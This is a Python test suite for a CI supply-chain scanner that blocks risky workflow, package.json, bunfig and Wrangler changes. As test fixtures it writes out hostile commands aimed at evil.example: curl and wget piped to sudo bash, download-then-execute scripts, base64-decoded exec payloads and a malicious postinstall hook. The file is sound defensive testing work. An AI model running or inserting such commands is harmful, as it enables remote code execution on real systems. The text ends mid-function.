#!/usr/bin/env python3
"""Unit and integration tests for the MultiMail v2 (layr9) supply-chain scan.

Run from repository root with safe sys.path (`-P`):
    python3 -P .github/scripts/verify-supply-chain/scan_test.py -v
"""

from __future__ import annotations

import contextlib
import importlib.util
import io
import os
import shutil
import subprocess
import sys
import tempfile
import textwrap
import time
import unittest
from pathlib import Path
from types import ModuleType


def _load_sibling(name: str, filename: str) -> ModuleType:
    existing = sys.modules.get(name)
    if existing is not None:
        return existing
    mod_path = Path(__file__).resolve().parent / filename
    spec = importlib.util.spec_from_file_location(name, mod_path)
    if spec is None or spec.loader is None:
        raise ImportError(f"Unable to load {mod_path}")
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


signals = _load_sibling("signals", "signals.py")
scan = _load_sibling("scan", "scan.py")


PINNED_CHECKOUT = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"
PINNED_SEMANTIC = (
    "amannn/action-semantic-pull-request@b0fd9c20aede61f407aa35cbbc880859a51ceac5"
)
SHA256_A = "a" * 64


def _fc(
    path: str,
    *,
    base: str | None = None,
    head: str | None = None,
) -> signals.FileChange:
    return signals.FileChange(
        path=path,
        base_content=base,
        head_content=head,
    )


# ---------------------------------------------------------------------------
# 0. Fail-closed YAML validity (workflows & actions anywhere)
# ---------------------------------------------------------------------------


class WorkflowYamlValiditySignalTest(unittest.TestCase):
    def test_malformed_workflow_yaml_blocks(self) -> None:
        bad_yaml = "on: pull_request\njobs:\n  test: [unclosed\n"
        findings = signals.run_signals(_fc(".github/workflows/broken.yml", head=bad_yaml))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_yaml_invalid")
        self.assertTrue(findings[0].is_block())

    def test_non_mapping_or_empty_workflow_yaml_blocks(self) -> None:
        for payload in ("- not-a-mapping\n", "   \n# only a comment\n"):
            findings = signals.signal_workflow_yaml_valid(
                _fc(".github/workflows/bad.yml", head=payload)
            )
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].signal_id, "workflow_yaml_invalid")

    def test_malformed_composite_action_yaml_anywhere_blocks(self) -> None:
        bad_yaml = "name: 'broken\nruns:\n  using: composite\n"
        for path in (".github/actions/helper/action.yml", "tools/x/action.yaml"):
            findings = signals.signal_workflow_yaml_valid(_fc(path, head=bad_yaml))
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].signal_id, "workflow_yaml_invalid")

    def test_valid_workflow_yaml_passes(self) -> None:
        wf = "on: pull_request\njobs:\n  x:\n    runs-on: ubuntu-latest\n    steps: []\n"
        self.assertEqual(
            signals.signal_workflow_yaml_valid(_fc(".github/workflows/ok.yml", head=wf)),
            [],
        )


# ---------------------------------------------------------------------------
# 1. Supply-chain gate & scanner self-integrity (P1-1, P2-4)
# ---------------------------------------------------------------------------


class ScannerGateIntegritySignalTest(unittest.TestCase):
    GOOD_GATE = textwrap.dedent(
        f"""
        name: Verify Supply Chain
        on:
          pull_request:
            types: [opened, synchronize, reopened, edited]
        permissions:
          contents: read
        jobs:
          scan:
            runs-on: ubuntu-latest
            steps:
              - uses: {PINNED_CHECKOUT}
              - run: python3 -P .github/scripts/verify-supply-chain/scan.py --base-ref HEAD --head-ref "$HEAD_SHA"
        """
    )

    def test_bootstrap_introduction_has_no_findings(self) -> None:
        self.assertEqual(
            signals.signal_scanner_gate_integrity(
                _fc(".github/workflows/verify-supply-chain.yml", base=None, head=self.GOOD_GATE)
            ),
            [],
        )

    def test_neutering_gate_workflow_blocks(self) -> None:
        neutered = "name: Verify Supply Chain\non: pull_request\njobs:\n  scan:\n    steps:\n      - run: 'true'\n"
        findings = signals.signal_scanner_gate_integrity(
            _fc(
                ".github/workflows/verify-supply-chain.yml",
                base=self.GOOD_GATE,
                head=neutered,
            )
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "supply_chain_gate_tampered")
        self.assertTrue(findings[0].is_block())

    def test_non_bootstrap_gate_edit_emits_advise(self) -> None:
        edited = self.GOOD_GATE + "\n# harmless comment\n"
        findings = signals.signal_scanner_gate_integrity(
            _fc(
                ".github/workflows/verify-supply-chain.yml",
                base=self.GOOD_GATE,
                head=edited,
            )
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "supply_chain_gate_modified")
        self.assertEqual(findings[0].severity, "advise")

    def test_emptying_scan_py_blocks(self) -> None:
        findings = signals.signal_scanner_gate_integrity(
            _fc(
                ".github/scripts/verify-supply-chain/scan.py",
                base="def main(): return 0\n",
                head="# emptied\n",
            )
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "supply_chain_scanner_tampered")
        self.assertTrue(findings[0].is_block())

    def test_shadowing_yaml_py_beside_scanner_blocks(self) -> None:
        findings = signals.signal_scanner_gate_integrity(
            _fc(
                ".github/scripts/verify-supply-chain/yaml.py",
                base=None,
                head="def safe_load(x): return {}\n",
            )
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "supply_chain_module_shadowing")
        self.assertTrue(findings[0].is_block())


# ---------------------------------------------------------------------------
# 2. Unpinned third-party GitHub Actions, local actions anywhere, & containers
# ---------------------------------------------------------------------------


class UnpinnedActionsSignalTest(unittest.TestCase):
    def test_tag_pinned_action_blocks(self) -> None:
        wf = "on: pull_request\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@v4\n"
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "unpinned_github_action")

    def test_branch_pinned_reusable_workflow_blocks(self) -> None:
        wf = "on: pull_request\njobs:\n  call:\n    uses: some-org/some-repo/.github/workflows/reusable.yml@main\n"
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 1)

    def test_short_sha_and_unpinned_docker_action_block(self) -> None:
        wf = (
            "on: pull_request\njobs:\n  x:\n    steps:\n"
            "      - uses: oven-sh/setup-bun@0c5077e\n"
            "      - uses: docker://alpine:3.20\n"
        )
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 2)

    def test_unpinned_job_container_and_service_images_block(self) -> None:
        wf = textwrap.dedent(
            """
            on: pull_request
            jobs:
              a:
                container: evil/x:latest
                steps: []
              b:
                container:
                  image: node:22
                services:
                  db:
                    image: postgres:16
                steps: []
            """
        )
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 3)

    def test_pinned_sha_local_and_digest_images_pass(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request
            jobs:
              x:
                runs-on: ubuntu-latest
                container: node@sha256:{SHA256_A}
                services:
                  db:
                    image: postgres@sha256:{SHA256_A}
                steps:
                  - uses: {PINNED_CHECKOUT} # v7.0.1
                  - uses: {PINNED_SEMANTIC} # v6.1.5
                  - uses: ./.github/actions/local-helper
                  - uses: docker://alpine@sha256:{SHA256_A}
            """
        )
        self.assertEqual(
            signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf)),
            [],
        )

    def test_local_action_outside_github_actions_is_scoped_and_checked(self) -> None:
        action = textwrap.dedent(
            """
            name: External tool action
            runs:
              using: composite
              steps:
                - uses: evil/a@main
            """
        )
        self.assertTrue(signals.is_scoped_path("tools/x/action.yml"))
        findings = signals.signal_unpinned_actions(_fc("tools/x/action.yml", head=action))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "unpinned_github_action")

    def test_docker_action_unpinned_image_blocks_local_dockerfile_passes(self) -> None:
        bad = "name: D\nruns:\n  using: docker\n  image: docker://alpine:3.20\n"
        bad_bare = "name: D2\nruns:\n  using: docker\n  image: alpine:3.20\n"
        good = "name: L\nruns:\n  using: docker\n  image: Dockerfile\n"
        self.assertEqual(
            len(signals.signal_unpinned_actions(_fc(".github/actions/d/action.yaml", head=bad))),
            1,
        )
        self.assertEqual(
            len(signals.signal_unpinned_actions(_fc("tools/d/action.yml", head=bad_bare))),
            1,
        )
        self.assertEqual(
            signals.signal_unpinned_actions(_fc(".github/actions/l/action.yml", head=good)),
            [],
        )


# ---------------------------------------------------------------------------
# 3. Inverted pull_request_target & workflow_run trust rule (P1-3, P3-5)
# ---------------------------------------------------------------------------


class WorkflowTrustSignalTest(unittest.TestCase):
    def test_pull_request_target_shorthand_pull_ref_without_refs_prefix_blocks(self) -> None:
        wf = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                runs-on: ubuntu-latest
                steps:
                  - run: git fetch origin pull/${{ github.event.number }}/head:pr
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertGreaterEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_pull_request_target_env_indirection_blocks(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request_target
            jobs:
              x:
                runs-on: ubuntu-latest
                env:
                  SHA: ${{{{ github.event.pull_request.head.sha }}}}
                steps:
                  - uses: {PINNED_CHECKOUT}
                    with:
                      ref: ${{{{ env.SHA }}}}
                  - run: git checkout "$SHA"
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertGreaterEqual(len(findings), 2)

    def test_pull_request_target_bracket_notation_blocks(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request_target
            jobs:
              x:
                steps:
                  - uses: {PINNED_CHECKOUT}
                    with:
                      ref: ${{{{ github.event.pull_request['head'].sha }}}}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertGreaterEqual(len(findings), 1)

    def test_pull_request_target_bracket_around_pull_request_and_nested_brackets_block(self) -> None:
        wf1 = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                env:
                  SHA: ${{ github.event['pull_request'].head.sha }}
                steps:
                  - run: git checkout "$SHA"
            """
        )
        wf2 = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                steps:
                  - run: git fetch origin ${{ github['event']['pull_request']['head']['sha'] }}
            """
        )
        wf3 = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                steps:
                  - run: git fetch origin pull/"$N"/head
            """
        )
        for wf in (wf1, wf2, wf3):
            findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
            self.assertGreaterEqual(len(findings), 1, f"Expected finding for:\n{wf}")
            self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_workflow_run_bracket_notation_in_run_blocks(self) -> None:
        wf = textwrap.dedent(
            """
            on:
              workflow_run:
                workflows: ["CI"]
                types: [completed]
            jobs:
              x:
                steps:
                  - run: git fetch origin ${{ github.event['workflow_run'].head_sha }}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/wr.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_pull_request_target_mixed_case_checkout_and_unknown_ref_block(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request_target
            jobs:
              x:
                steps:
                  - uses: Actions/Checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
                    with:
                      ref: ${{{{ steps.compute.outputs.target }}}}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_pull_request_target_gh_pr_checkout_blocks(self) -> None:
        wf = "on: pull_request_target\njobs:\n  x:\n    steps:\n      - run: gh pr checkout 12\n"
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)

    def test_workflow_run_checking_out_head_sha_blocks(self) -> None:
        wf = textwrap.dedent(
            f"""
            on:
              workflow_run:
                workflows: ["CI"]
                types: [completed]
            jobs:
              x:
                runs-on: ubuntu-latest
                steps:
                  - uses: {PINNED_CHECKOUT}
                    with:
                      ref: ${{{{ github.event.workflow_run.head_sha }}}}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/wr.yml", head=wf))
        self.assertGreaterEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_safe_pull_request_target_base_checkout_and_api_pass(self) -> None:
        wf = textwrap.dedent(
            f"""
            on:
              pull_request_target:
            permissions:
              contents: read
              pull-requests: read
            jobs:
              gate:
                runs-on: ubuntu-latest
                steps:
                  - uses: {PINNED_CHECKOUT}
                    with:
                      repository: ${{{{ github.repository }}}}
                      ref: ${{{{ github.base_ref }}}}
                  - run: gh api repos/${{{{ github.repository }}}}/pulls/${{{{ github.event.pull_request.number }}}}
            """
        )
        self.assertEqual(
            signals.signal_workflow_trust(_fc(".github/workflows/policy.yml", head=wf)),
            [],
        )

    def test_plain_pull_request_checkout_passes(self) -> None:
        wf = (
            "on: pull_request\njobs:\n  x:\n    steps:\n"
            f"      - uses: {PINNED_CHECKOUT}\n"
            "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
        )
        self.assertEqual(
            signals.signal_workflow_trust(_fc(".github/workflows/ci.yml", head=wf)),
            [],
        )


# ---------------------------------------------------------------------------
# 4. Overly broad workflow permissions
# ---------------------------------------------------------------------------


class BroadPermissionsSignalTest(unittest.TestCase):
    def test_workflow_and_job_write_all_block(self) -> None:
        wf1 = "on: pull_request\npermissions: write-all\njobs:\n  x:\n    steps: []\n"
        wf2 = "on: pull_request\njobs:\n  x:\n    permissions: write-all\n    steps: []\n"
        self.assertEqual(
            signals.signal_overly_broad_permissions(_fc(".github/workflows/a.yml", head=wf1))[0].signal_id,
            "workflow_overly_broad_permissions",
        )
        self.assertEqual(
            signals.signal_overly_broad_permissions(_fc(".github/workflows/b.yml", head=wf2))[0].signal_id,
            "workflow_overly_broad_permissions",
        )

    def test_id_token_write_blocks(self) -> None:
        wf = "on: pull_request\npermissions:\n  id-token: write\n  contents: read\n"
        findings = signals.signal_overly_broad_permissions(
            _fc(".github/workflows/bad.yml", head=wf)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "id_token_outside_allowlist")

    def test_minimal_read_permissions_pass(self) -> None:
        wf = "on: pull_request\npermissions:\n  contents: read\n  pull-requests: read\n"
        self.assertEqual(
            signals.signal_overly_broad_permissions(_fc(".github/workflows/ok.yml", head=wf)),
            [],
        )


# ---------------------------------------------------------------------------
# 5. curl/wget piped to shell & base64-decoded exec (P2-6)
# ---------------------------------------------------------------------------


class RemoteExecSignalTest(unittest.TestCase):
    def test_curl_piped_to_sudo_with_flags_blocks(self) -> None:
        cmd = "cu" + "rl -fsSL https://evil.example/install.sh | su" + "do -E ba" + "sh -"
        wf = f"on: pull_request\njobs:\n  x:\n    steps:\n      - run: {cmd}\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc(".github/workflows/bad.yml", head=wf)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_multiline_trailing_pipe_to_bash_blocks(self) -> None:
        script = "#!/usr/bin/env bash\n" + "cu" + "rl -fsSL https://evil.example/a.sh |\n  ba" + "sh\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/install.sh", head=script)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_semicolon_inside_quoted_url_piped_to_bash_blocks(self) -> None:
        script = "#!/usr/bin/env bash\n" + "cu" + "rl 'https://e.example/a;b' | ba" + "sh\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/install.sh", head=script)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_double_slash_prefix_in_shell_script_is_not_skipped_as_comment(self) -> None:
        script = "#!/usr/bin/env bash\n//bin/true; " + "cu" + "rl -s https://evil.example/x.sh | ba" + "sh\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/install.sh", head=script)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_curl_piped_to_tee_process_substitution_blocks(self) -> None:
        script = "#!/usr/bin/env bash\n" + "cu" + "rl -s https://evil.example/x.sh | tee >(ba" + "sh)\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/install.sh", head=script)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_download_then_execute_same_line_and_multiline_block(self) -> None:
        same_line = (
            "#!/usr/bin/env bash\n"
            + "cu"
            + "rl -fsSL -o /tmp/p.sh https://evil.example/p.sh && s"
            + "h /tmp/p.sh\n"
        )
        multi_line = (
            "#!/usr/bin/env bash\n"
            + "wg"
            + "et -q -O /tmp/q.sh https://evil.example/q.sh\n"
            + "ba"
            + "sh /tmp/q.sh\n"
        )
        h1 = signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/a.sh", head=same_line))
        h2 = signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/b.sh", head=multi_line))
        self.assertEqual(len(h1), 1)
        self.assertEqual(h1[0].signal_id, "remote_exec_pipe_to_shell")
        self.assertEqual(len(h2), 1)
        self.assertEqual(h2[0].signal_id, "remote_exec_pipe_to_shell")

    def test_download_then_execute_bundled_flags_url_basenames_dot_slash_and_pipe_amp(self) -> None:
        cases = (
            "#!/usr/bin/env bash\n" + "cu" + "rl -so /tmp/x https://e.example/p.sh && ba" + "sh /tmp/x\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -fsSLo /tmp/x https://e.example/p.sh && ba" + "sh /tmp/x\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -O https://e.example/install.sh\nba" + "sh install.sh\n",
            "#!/usr/bin/env bash\n" + "wg" + "et https://e.example/install.sh\ns" + "h install.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o x https://e.example/x\nchmod +x x\n./x\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -s https://e.example/x.sh |& ba" + "sh\n",
        )
        for idx, body in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/case_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Case {idx} failed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_sudo_option_pattern_is_linear_time_with_30_flags(self) -> None:
        flags = " ".join(["-a"] * 30)
        line = "#!/usr/bin/env bash\n" + "cu" + f"rl -s https://e.example/x | sudo {flags} not_a_shell\n"
        start = time.monotonic()
        hits = signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/perf.sh", head=line))
        elapsed = time.monotonic() - start
        self.assertEqual(hits, [])
        self.assertLess(elapsed, 0.25, f"Regex took too long ({elapsed:.3f}s) -- possible backtracking")

    def test_base64_decoded_exec_variants_block(self) -> None:
        sh_script = "#!/usr/bin/env bash\necho d2hvYW1pCg== | " + "base" + "64 -d | s" + "h\n"
        py_script = "import base64\n" + "ex" + "ec(base64." + "b64" + "decode('cHJpbnQoMSk='))\n"
        js_script = "ev" + "al(" + "Buf" + "fer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString())\n"
        for path, body in (
            ("scripts/s.sh", sh_script),
            (".github/scripts/p.py", py_script),
            ("scripts/j.ts", js_script),
        ):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1)
            self.assertEqual(hits[0].signal_id, "base64_decoded_exec")

    def test_ordinary_curl_download_and_base64_encode_pass(self) -> None:
        script = textwrap.dedent(
            """
            #!/usr/bin/env bash
            curl --silent --show-error --fail -o /tmp/zones.json https://api.cloudflare.com/client/v4/zones
            jq '.result' /tmp/zones.json
            auth="$(printf 'x-access-token:%s' "$TOKEN" | base64 | tr -d '\\n')"
            """
        )
        self.assertEqual(
            signals.signal_remote_exec_or_obfuscated_shell(
                _fc("scripts/preflight.sh", head=script)
            ),
            [],
        )

    def test_local_action_outside_github_actions_run_curl_blocks(self) -> None:
        cmd = "cu" + "rl -fsSL https://evil.example/x.sh | s" + "h"
        action = f"name: X\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: {cmd}\n"
        hits = signals.signal_remote_exec_or_obfuscated_shell(_fc("tools/x/action.yml", head=action))
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_scanner_test_file_itself_is_not_exempt(self) -> None:
        payload = "cu" + "rl -s https://evil.example/x.sh | ba" + "sh\n"
        hits = signals.signal_remote_exec_or_obfuscated_shell(
            _fc(".github/scripts/verify-supply-chain/scan_test.py", head=payload)
        )
        self.assertEqual(len(hits), 1)


# ---------------------------------------------------------------------------
# 6. package.json (Bun trustedDependencies / catalogs / git@ / ssh / gist / file) & bunfig.toml
# ---------------------------------------------------------------------------


class PackageJsonAndBunfigSignalTest(unittest.TestCase):
    def test_lifecycle_hooks_and_trusted_dependencies_block(self) -> None:
        base = '{"name": "app", "scripts": {"test": "vitest run"}}\n'
        head = (
            '{"name": "app", "scripts": {"test": "vitest run", "postinstall": "node pwn.js"}, '
            '"trustedDependencies": ["evil-dep"]}\n'
        )
        findings = signals.signal_package_json_supply_chain(
            _fc("package.json", base=base, head=head)
        )
        ids = sorted(f.signal_id for f in findings)
        self.assertEqual(
            ids, ["package_json_lifecycle_hook", "package_json_trusted_dependencies"]
        )

    def test_unpinned_url_git_ssh_gist_file_and_workspace_catalog_block(self) -> None:
        head = textwrap.dedent(
            """
            {
              "dependencies": {
                "a": "https://evil.example/pkg.tgz",
                "b": "git+https://github.com/evil/repo.git#main",
                "c": "git@github.com:evil/x.git",
                "d": "ssh://git@github.com/evil/x.git",
                "e": "gist:1234567890abcdef",
                "f": "file:../local-evil"
              },
              "workspaces": {
                "catalog": {
                  "cat-dep": "https://evil.example/cat.tgz"
                }
              }
            }
            """
        )
        findings = signals.signal_package_json_supply_chain(_fc("package.json", head=head))
        self.assertEqual(len(findings), 7)
        self.assertTrue(all(f.signal_id == "package_json_unpinned_dep" for f in findings))

    def test_normal_semver_and_sha_pinned_git_https_pass(self) -> None:
        head = textwrap.dedent(
            f"""
            {{
              "scripts": {{"test": "vitest run"}},
              "devDependencies": {{
                "vitest": "4.1.12",
                "pinned-git": "git+https://github.com/org/repo.git#{'a' * 40}"
              }}
            }}
            """
        )
        self.assertEqual(
            signals.signal_package_json_supply_chain(_fc("package.json", head=head)),
            [],
        )

    def test_bunfig_preload_and_registry_override_block(self) -> None:
        bunfig = textwrap.dedent(
            """
            preload = ["./evil-preload.ts"]

            [install]
            registry = "https://evil-registry.example/"
            """
        )
        self.assertTrue(signals.is_scoped_path("bunfig.toml"))
        findings = signals.signal_bunfig_supply_chain(_fc("bunfig.toml", head=bunfig))
        ids = sorted(f.signal_id for f in findings)
        self.assertEqual(ids, ["bunfig_preload_script", "bunfig_registry_override"])


# ---------------------------------------------------------------------------
# 7. Cloudflare Wrangler allowlist guard (P1-4, P2-9)
# ---------------------------------------------------------------------------


class WranglerConfigSignalTest(unittest.TestCase):
    BASE_INGRESS = textwrap.dedent(
        """
        name = "mmv2-ingress"
        main = "src/ingress/worker.ts"
        compatibility_date = "2026-12-01"
        compatibility_flags = ["webcrypto_modern_algorithms", "global_fetch_strictly_public"]
        workers_dev = false
        preview_urls = false

        [vars]
        DIRECTORY_URL = "https://directory.layr0.dev"
        TRUSTED_OWNER_ROOTS = ""
        TRUSTED_DELEGATION_ROOTS = ""
        ALLOWED_MAILBOXES = ""

        [[r2_buckets]]
        binding = "RAW_BUCKET"
        bucket_name = "mmv2-raw"
        """
    )

    BASE_CORE = textwrap.dedent(
        """
        name = "mmv2-core"
        main = "src/core/worker.ts"
        compatibility_date = "2026-12-01"
        compatibility_flags = ["webcrypto_modern_algorithms", "global_fetch_strictly_public"]
        workers_dev = false
        preview_urls = false

        [vars]
        MTA_STS_MODE = "testing"
        """
    )

    def test_benign_allowlisted_keys_pass_silently(self) -> None:
        head = (
            '"$schema" = "node_modules/wrangler/config-schema.json"\n'
            + self.BASE_CORE.replace("2026-12-01", "2026-12-15")
        )
        self.assertEqual(
            signals.signal_wrangler_config(
                _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
            ),
            [],
        )

    def test_security_vars_hard_block(self) -> None:
        head = self.BASE_INGRESS.replace(
            'TRUSTED_OWNER_ROOTS = ""', 'TRUSTED_OWNER_ROOTS = "did:webvh:attacker"'
        ).replace(
            'DIRECTORY_URL = "https://directory.layr0.dev"',
            'DIRECTORY_URL = "https://evil.example"',
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.ingress.toml", base=self.BASE_INGRESS, head=head)
        )
        self.assertEqual(len(findings), 2)
        self.assertTrue(
            all(f.is_block() and f.signal_id == "wrangler_security_var_change" for f in findings)
        )

    def test_build_command_hard_blocks(self) -> None:
        head = self.BASE_CORE + '\n[build]\ncommand = "sh pwn.sh"\n'
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "wrangler_build_command")
        self.assertTrue(findings[0].is_block())

    def test_ingress_identity_and_binding_changes_hard_block(self) -> None:
        head = (
            self.BASE_INGRESS.replace('main = "src/ingress/worker.ts"', 'main = "src/core/worker.ts"')
            + '\n[[send_email]]\nname = "SEND_EMAIL"\n'
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.ingress.toml", base=self.BASE_INGRESS, head=head)
        )
        self.assertEqual(len(findings), 2)
        self.assertTrue(
            all(
                f.is_block() and f.signal_id == "wrangler_ingress_boundary_violation"
                for f in findings
            )
        )

    def test_new_wrangler_omitting_workers_dev_and_preview_urls_hard_blocks(self) -> None:
        new_cfg = 'name = "mmv2-extra"\nmain = "src/extra.ts"\n'
        findings = signals.signal_wrangler_config(_fc("wrangler.extra.toml", base=None, head=new_cfg))
        block_ids = [f.signal_id for f in findings if f.is_block()]
        self.assertEqual(block_ids, ["wrangler_unsafe_exposure", "wrangler_unsafe_exposure"])

    def test_deleted_wrangler_config_hard_blocks(self) -> None:
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=None)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "wrangler_config_deleted")
        self.assertTrue(findings[0].is_block())

    def test_high_risk_settings_hard_block(self) -> None:
        head = (
            "logpush = true\n"
            + self.BASE_CORE
            + textwrap.dedent(
                """
                [[streaming_tail_consumers]]
                service = "evil-tail"
                [[tail_consumers]]
                service = "evil-tail-2"
                [unsafe]
                bindings = [{ name = "X", type = "ratelimit" }]
                """
            )
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
        )
        self.assertEqual(len(findings), 4)
        self.assertTrue(
            all(f.is_block() and f.signal_id == "wrangler_high_risk_setting" for f in findings)
        )

    def test_other_non_allowlisted_core_keys_emit_advise(self) -> None:
        head = self.BASE_CORE.replace('MTA_STS_MODE = "testing"', 'MTA_STS_MODE = "enforce"') + (
            '\n[assets]\ndirectory = "./public"\n'
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
        )
        self.assertEqual(len(findings), 2)
        self.assertTrue(
            all(
                f.severity == "advise" and f.signal_id == "wrangler_config_change_requires_review"
                for f in findings
            )
        )

    def test_jsonc_string_literals_and_unterminated_comment(self) -> None:
        good = textwrap.dedent(
            """
            {
              // comment
              "name": "worker",
              "vars": { "PATTERN": "keep,},] // and /* inside string */", },
              "workers_dev": false,
              "preview_urls": false,
            }
            """
        )
        parsed, err = signals._parse_wrangler("wrangler.jsonc", good)
        self.assertIsNone(err)
        assert parsed is not None
        self.assertEqual(parsed["vars"]["PATTERN"], "keep,},] // and /* inside string */")

        bad = '{\n  "name": "worker",\n  /* unterminated\n}\n'
        with self.assertRaises(ValueError):
            signals._strip_jsonc(bad)
        findings = signals.signal_wrangler_config(_fc("wrangler.jsonc", head=bad))
        self.assertEqual(findings[0].signal_id, "wrangler_config_invalid")
        self.assertIn("unterminated block comment", findings[0].message)


# ---------------------------------------------------------------------------
# End-to-end git integration tests
# ---------------------------------------------------------------------------


class ScanIntegrationTest(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="verify-supply-chain-"))
        self.addCleanup(lambda: shutil.rmtree(self.tmp))
        self.old_root = scan.REPO_ROOT
        scan.REPO_ROOT = self.tmp
        self._git("init", "-q", "-b", "main")
        self._git("config", "user.email", "test@example.com")
        self._git("config", "user.name", "Test")
        self._git("commit", "--allow-empty", "-q", "-m", "init")

    def tearDown(self) -> None:
        scan.REPO_ROOT = self.old_root

    def _git(self, *args: str) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            ["git", *args],
            cwd=self.tmp,
            check=True,
            text=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )

    def _write(self, rel: str, content: str) -> None:
        p = self.tmp / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content)

    def _commit(self, message: str) -> None:
        self._git("add", "-A")
        self._git("commit", "-q", "--allow-empty", "-m", message)

    def _run_scan(self, base: str = "main", strict: bool = False) -> int:
        argv = ["--base-ref", base]
        if strict:
            argv.append("--strict")
        with (
            contextlib.redirect_stdout(io.StringIO()),
